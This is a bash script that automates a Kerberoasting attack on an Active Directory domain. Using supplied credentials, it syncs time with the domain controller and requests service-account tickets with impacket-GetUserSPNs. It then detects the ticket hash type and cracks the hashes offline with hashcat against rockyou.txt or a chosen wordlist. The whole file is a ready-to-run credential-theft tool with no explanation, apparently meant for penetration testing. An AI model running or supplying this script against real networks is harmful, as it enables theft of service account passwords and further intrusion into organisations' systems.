#!/bin/bash

CURRENT_DATE=$(date +%Y-%m-%d)
DOMAIN=""
USERNAME=""
PASSWORD=""
DC_IP=""
OUTPUT_FILE="kerberoast_$CURRENT_DATE.txt"
DEFAULT_WORDLIST="/usr/share/wordlists/rockyou.txt"
WORDLIST=""
HASH_MODE=0

while getopts "hd:u:p:i:w:" opt; 
do
	case $opt in 
		h) echo "Usage: $0 [-d Domain] [-u Username] [-p Password] [-i DC IP] [-w wordlist]"
		exit 1;;
		d) DOMAIN="$OPTARG";;
		u) USERNAME="$OPTARG";;
		p) PASSWORD="$OPTARG";;
		i) DC_IP="$OPTARG";;
		w) WORDLIST="$OPTARG";;
	esac
done	

if [ "$#" -lt 4 ]
then
	exit 1
fi

request_spn() {

faketime "$(ntpdate -q $DC_IP | awk '{print $1, $2}')" impacket-GetUserSPNs "$DOMAIN"/"$USERNAME":"$PASSWORD" -dc-ip $DC_IP -request -outputfile "$OUTPUT_FILE" 

mode="$(head -c 12 "$OUTPUT_FILE")"

if [ "$mode" == '$krb5tgs$23$' ]
then
	HASH_MODE=13100
elif [ "$mode" == '$krb5tgs$17$' ]
then
	HASH_MODE=19600
elif [ "$mode" == '$krb5tgs$18$' ]
then
	HASH_MODE=19700
else
	echo "Unknown hash type"
	exit 1
fi
}

crack_hash() {

	if [ -n "$WORDLIST" ]
	then		
		hashcat -m "$HASH_MODE" "$OUTPUT_FILE" "$WORDLIST"
	else
		hashcat -m "$HASH_MODE" "$OUTPUT_FILE" "$DEFAULT_WORDLIST"
	fi
}

main() {
	request_spn
	crack_hash
}

main